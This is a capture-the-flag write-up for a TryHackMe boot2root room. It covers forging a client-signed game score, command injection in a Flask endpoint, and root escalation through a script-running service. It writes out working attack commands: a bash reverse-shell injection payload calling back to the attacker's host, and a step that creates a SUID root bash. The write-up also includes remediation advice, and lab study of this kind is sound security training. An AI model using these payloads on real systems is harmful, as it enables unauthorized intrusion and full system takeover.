---
title: "Cypher Creek — The Unwinnable Game (Yeti's Ransom Portal)"
date: 2026-12-03 20:00:00 +0000
categories: ["Advent of Cyber 2026", "Boot2Root"]
tags: [boot2root, web, flask, command-injection, client-side, hmac, linux, privesc, thm]
lang: en
ctf: "TryHackMe — Advent of Cyber 2026"
category_label: "Boot2Root"
difficulty: easy
points: 60
flag_format: "THM{...}"
author: alwil17
toc: true
---

> **TL;DR** — The Bandit Yeti's "ransom portal" is a Flask app hiding a whack-a-Yeti game that is rigged to be unwinnable. But the game signs scores with an HMAC key shipped to the browser, so any score can be forged to unlock the `/vault`. The vault's "file recovery" box concatenates your input straight into a shell command — command injection gives a shell as `relay`. From there a world-readable key-rotation script derives the `operator` password from `hostname + a fixed salt`, so you `su` to `operator`; and a root service runs **any** script `operator` drops into their own maintenance folder, which hands over root. Flag values are intentionally not reproduced here — capture your own on the box.

> [!NOTE]
> Event: [TryHackMe — Advent of Cyber 2026](https://tryhackme.com/adventofcyber26) ·
> Room: [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d).
> No flags, passwords, or cracked hashes appear in this writeup; run the chain on your own
> instance to collect them.

## 1. Challenge Briefing

### Description

> [Advent of Cyber 2026](https://tryhackme.com/adventofcyber26) — Side Quest 1.
> Room: [*The Unwinnable Game*](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) —
> "The Unwinnable game and the start to Sidequests 2026!" · **Boot 2 Root · Easy · 60 pts**
>
> **❄️ Welcome to Cypher Creek.** You came up here for a quiet month off. Five of you, from
> Wareville. The kind of people who get paid to break into things, and who still, somehow,
> fell for this year's phish. A cabin, some snow, no laptops. That was the plan.
>
> Then you met Sheriff Hashley at the diner, and she poured you the last of the coffee, and
> she told you about the Creek.
>
> > "Five years now. Whole town got locked up one winter (tills, records, the lot) and a note
> > went up on the portal in the square. Said if we ever wanted our files back, all we had to
> > do was beat the game. Just beat the game. Folks have been feeding that thing quarters and
> > nerve ever since. Nobody's ever won. I don't think anybody's meant to."
> >
> > "They say it's the Yeti. They always say it's the Yeti. Maybe this year somebody who knows
> > what they're lookin' at could prove it."
>
> The ransom portal is still up in the square, taunting the town. That's where this starts —
> not by beating the Yeti's game, but by refusing to play it fair.
>
> **🎯 Objective:** Take back the town's files, work your way onto the machine behind the
> portal, and find out who's really running it. There are 5 flags on this box.
>
> **📜 Rules of engagement:** Scope is the single target box over VPN. Flag format `THM{...}`.
> Everything you need is on the box or in your browser — no wordlist, no external service, no
> brute force. *"If you're spraying passwords, you've wandered off."*

Everything lives on the remote lab machine; no files are distributed.

### Target

| Item | Value |
|------|-------|
| Room | [tryhackme.com/room/sq1-the-unwinnable-game-se4d](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) |
| Host | `<TARGET>` — the box IP, which rotates per launch |
| Services | `22/tcp` OpenSSH 9.6p1, `31337/tcp` HTTP (Werkzeug / Flask) |
| Credentials | None provided |
| Flag format | `THM{...}` |

### Milestone flags

The box drops five `THM{...}` flags along the chain. Values are **not** reproduced here —
follow the steps on your own instance to capture them.

| # | Location | Lesson |
|---|----------|--------|
| 1 | `/vault` web page | HMAC signing key shipped to the browser |
| 2 | `/home/relay/user.txt` | Command injection in the "recover" endpoint |
| 3 | `/opt/cypher-stream/flag_enum.txt` | Secret left in a world-readable file |
| 4 | `/home/operator/operator.txt` | Password derived from public values |
| 5 | `/root/root.txt` | Root runs operator-owned scripts from a writable dir |

### Constraints

- Shared lab: the IP (and the host-derived operator password) change on each launch.
- No flags, passwords, or derived hashes are published in this writeup; capture your own on
  the box.

## 2. Environment and Prerequisites

| Tool | Version | Purpose |
|------|---------|---------|
| `rustscan` | 2.x | Fast TCP port discovery (feeds nmap) |
| `nmap` | 7.9x | Service/script scan on the open ports |
| a web browser | any | Reading client JS; forging the score via DevTools |
| `curl` + `openssl` | system | Scriptless HTTP + HMAC from the terminal |
| `nc` (netcat) | system | Reverse-shell listener |

```bash
# Set these once and reuse them for the whole box.
export TARGET=10.129.0.0        # <-- your box IP (it rotates each launch)
export LHOST=10.14.0.0          # <-- your VPN (tun0) IP, from: ip addr show tun0
```

No compile or extraction step is required.

## 3. Reconnaissance and Information Gathering

### 3.1 Port discovery

**Objective:** find the reachable services quickly, then fingerprint only those.

**Command:**

```bash
rustscan -b 500 -a $TARGET -- -sC -sV -Pn
```

**Decisive output (trimmed):**

```
22/tcp    open  ssh   OpenSSH 9.6p1 Ubuntu
31337/tcp open  http  Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-title: Cypher Creek Ransom Portal
```

Two doors. Port 22 is standard SSH (it will turn out to be **key-only** — no password
login, which matters later). Port 31337 is a Python **Flask** app titled *Cypher Creek
Ransom Portal* — our way in.

### 3.2 The portal

Open `http://<TARGET>:31337/`. It is a "whack-the-Yeti" click game with a scoreboard.
Play one round and the trap is obvious: after a few hits the click window collapses toward
~10 ms, so a legitimately high score is impossible. The room name — *The Unwinnable Game* —
is the hint. We are not meant to play; we are meant to break the scoring.

## 4. Analysis

### 4.1 The game trusts a secret it gives away

The page loads `http://<TARGET>:31337/static/game.js`. Its very first line:

```js
const SCORE_SECRET = "…";   // a signing key, hard-coded and shipped to every browser
```

Further down, the client signs each score before sending it:

```js
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
}
```

**Root cause:** the server validates scores with an HMAC, but the HMAC key is delivered to
every browser. A signature only proves the sender *holds the key* — and everyone who loads
the page holds it. So we can sign any score, including a winning one (the server's threshold
is `50`). Winning sets `session["won"] = true`, and `/vault` only checks that flag.

### 4.2 The vault "recovers files" by running a shell

Once in the vault, a recovery form POSTs a `household` value to `/api/recover`. The response
text — *"searching the Cypher Stream for '`<your input>`'"* — strongly suggests the input is
interpolated into a command. The app source (readable once we have a shell) confirms it:

```python
cmd = "/opt/cypher-stream/recover.sh " + household   # user input glued into a shell string
subprocess.check_output(cmd, shell=True, ...)
```

That is textbook OS command injection: a `;` in `household` starts a second command running
as the web user, `relay`.

## 5. Exploitation

### 5.1 Flag 1 — forge a winning score

**Easiest (browser):** on the game page, open DevTools (F12) → Console and run the signing
function the page already defines, then visit the vault:

```js
submitScore(50)      // signs "50" with the leaked key and submits it
```

Then browse to `http://<TARGET>:31337/vault` — the page shows **Flag 1** (`THM{neve…}`).

**Scriptless terminal equivalent** (also captures the session cookie we reuse next):

```bash
# Pull the signing key straight out of game.js (so no secret is hard-coded here)
KEY=$(curl -s http://$TARGET:31337/static/game.js | sed -n 's/.*SCORE_SECRET = "\([^"]*\)".*/\1/p')

# Sign the winning score with that key
SIG=$(printf '50' | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}')

# Submit it, saving the "won" session cookie
curl -s -c cookies.txt -X POST http://$TARGET:31337/api/score \
     -H 'Content-Type: application/json' \
     -d "{\"score\":50,\"sig\":\"$SIG\"}"

# Open the vault with that cookie — Flag 1 is in the page
curl -s -b cookies.txt http://$TARGET:31337/vault | grep -o 'THM{[^}]*}'
```

```
{"message":"That's... not supposed to happen.","ok":true,"won":true}
THM{… flag 1, redacted …}
```

### 5.2 Confirm command injection → shell as `relay`

With the `won` cookie, a benign injection proves code execution:

```bash
curl -s -b cookies.txt -X POST http://$TARGET:31337/api/recover \
     --data-urlencode 'household=creekside_inn; id'
```

```
[recover] searching the Cypher Stream for 'creekside_inn'...
...
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

Rather than drive one command per request, upgrade to a real shell.

**Listener (your box):**

```bash
nc -lvnp 4444
```

**Trigger (one request, then it returns):**

```bash
curl -s -b cookies.txt -X POST http://$TARGET:31337/api/recover \
  --data-urlencode "household=creekside_inn; setsid bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1' & #"
```

Catch it, then stabilise the TTY so `su` works later:

```bash
# in the caught shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then on your box:
stty raw -echo; fg
# press Enter twice
```

### 5.3 Flag 2 — user.txt

```bash
cat /home/relay/user.txt      # -> Flag 2 (THM{...}, redacted)
```

### 5.4 Flag 3 — a secret left on disk

The app's own directory is readable by `relay`:

```bash
ls -la /opt/cypher-stream
cat /opt/cypher-stream/flag_enum.txt   # -> Flag 3 (THM{...}, redacted)
```

### 5.5 Flag 4 — rebuild the operator password

`keygen.py` in that same folder derives the `operator` password deterministically:

```python
ROTATION_SALT = "…"   # a fixed salt, hard-coded right there in the script

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

Both ingredients (the box's hostname and a hard-coded salt) are right here, so we simply run
the tool to print **this instance's** password:

```bash
hostname
python3 /opt/cypher-stream/keygen.py
```

```
tryhackme-<id>
<16 hex chars — the operator password for THIS instance; not reproduced here>
```

SSH is key-only, so the password is useless remotely — but `su` on the box accepts it. This
is why we stabilised the TTY earlier:

```bash
su operator            # paste the 16-hex password that keygen.py printed
cat /home/operator/operator.txt    # -> Flag 4 (THM{...}, redacted)
```

### 5.6 Flag 5 — root via the maintenance runner

Read `relay-maintenance-runner.py` (it is the unit `relay-maintenance.service`, running as
**root**). In plain terms, on a loop it does:

> For every **regular file owned by `operator`** in `/home/operator/maintenance/`, run it
> with `/bin/bash`, then delete it.

We are `operator`, and that directory is ours — so anything we drop there executes as root.
From the `operator` shell:

```bash
mkdir -p /home/operator/maintenance
cat > /home/operator/maintenance/ztask.sh <<'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/rootflag.txt
chmod 644 /tmp/rootflag.txt
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /home/operator/maintenance/ztask.sh
```

Wait ~10 seconds for root's loop, then collect the prize (as any user):

```bash
cat /tmp/rootflag.txt     # -> Flag 5 / root (THM{...}, redacted)
/tmp/rootbash -p          # live root shell: euid=0(root)
```

## 6. Flags

All five use the `THM{...}` format. Values are intentionally **not** published — run the
chain on your own instance to capture them.

```
Flag 1  web /vault
Flag 2  /home/relay/user.txt
Flag 3  /opt/cypher-stream/flag_enum.txt
Flag 4  /home/operator/operator.txt
Flag 5  /root/root.txt   ← root
```

## 7. Dead ends & troubleshooting

- **Trying to actually win the game.** The click window shrinks to ~10 ms by design; a legit
  high score is practically impossible. The intended path is forging the score, not playing.
- **`/vault` says you haven't won.** The `won` flag lives in the session cookie. Forge the
  score and read the vault from the *same* browser/cookie jar.
- **SSH as `operator` with the derived password.** Fails — the box is key-only
  (`Permission denied (publickey)`). The password only works locally via `su`, which needs a
  TTY; hence the `pty.spawn` + `stty raw -echo; fg` upgrade.
- **Nothing happens after dropping the maintenance script.** The file must be **owned by
  `operator`** (create it while `su`'d to operator) and needs ~10 s. The runner deletes the
  file after executing it, so if `ztask.sh` vanished, it ran — check `/tmp/rootflag.txt`.

## 8. Lessons & remediation

| Weakness | Root cause | Fix |
|----------|-----------|-----|
| Client-side scoreboard trusted | HMAC signing key shipped in `game.js`; a signature everyone can produce proves nothing | Keep secrets server-side; make score/state authoritative on the server, never signed by the client |
| Command injection in `/api/recover` | User input concatenated into a `shell=True` string | Pass an argument list (`subprocess.run(["recover.sh", household])`); never build shell strings from input |
| Secret in a world-readable file | `flag_enum.txt` / `keygen.py` readable by the low-priv user | Least-privilege file modes; keep secrets out of app-adjacent files |
| Password derived from public values | `sha256(hostname + fixed salt)` — both knowable on the box | Use real randomness, store the hash safely, rotate out-of-band |
| Root runs user-owned scripts | A root service executes any `operator`-owned file in a user-writable dir | Require root ownership of the dir *and* the files; validate content; avoid running arbitrary scripts |

## Appendix A — Minimal command reference

```bash
# Recon
rustscan -b 500 -a $TARGET -- -sC -sV -Pn

# Flag 1: forge score, open vault (terminal route)
KEY=$(curl -s http://$TARGET:31337/static/game.js | sed -n 's/.*SCORE_SECRET = "\([^"]*\)".*/\1/p')
SIG=$(printf '50' | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}')
curl -s -c cookies.txt -X POST http://$TARGET:31337/api/score \
     -H 'Content-Type: application/json' -d "{\"score\":50,\"sig\":\"$SIG\"}"
curl -s -b cookies.txt http://$TARGET:31337/vault | grep -o 'THM{[^}]*}'

# Reverse shell (listener: nc -lvnp 4444)
curl -s -b cookies.txt -X POST http://$TARGET:31337/api/recover \
  --data-urlencode "household=creekside_inn; setsid bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1' & #"

# On the box: user -> operator -> root
cat /home/relay/user.txt
python3 /opt/cypher-stream/keygen.py          # prints this instance's operator password
su operator                                   # then: cat /home/operator/operator.txt
# drop a script in /home/operator/maintenance/ (owned by operator) -> root runs it
```

## Appendix B — Raw evidence (trimmed)

```text
$ rustscan -b 500 -a <TARGET> -- -sC -sV -Pn
22/tcp    open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
31337/tcp open  http  Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-title: Cypher Creek Ransom Portal

$ head -1 game.js
const SCORE_SECRET = "…";   # signing key shipped to the browser (value redacted)

$ curl ... /api/score   ->  {"ok":true,"won":true}
$ curl ... /api/recover --data 'household=creekside_inn; id'
uid=1001(relay) gid=1001(relay) groups=1001(relay)

$ ls -la /opt/cypher-stream
-rwxr-x--- relay relay  flag_enum.txt
-rwxr-x--- relay relay  keygen.py
-rwxr-x--- relay relay  recover.sh
-rw-r--r-- root  root   relay-maintenance-runner.py   # the root service's script

$ /tmp/rootbash -p -c id
uid=1001(relay) ... euid=0(root)
```
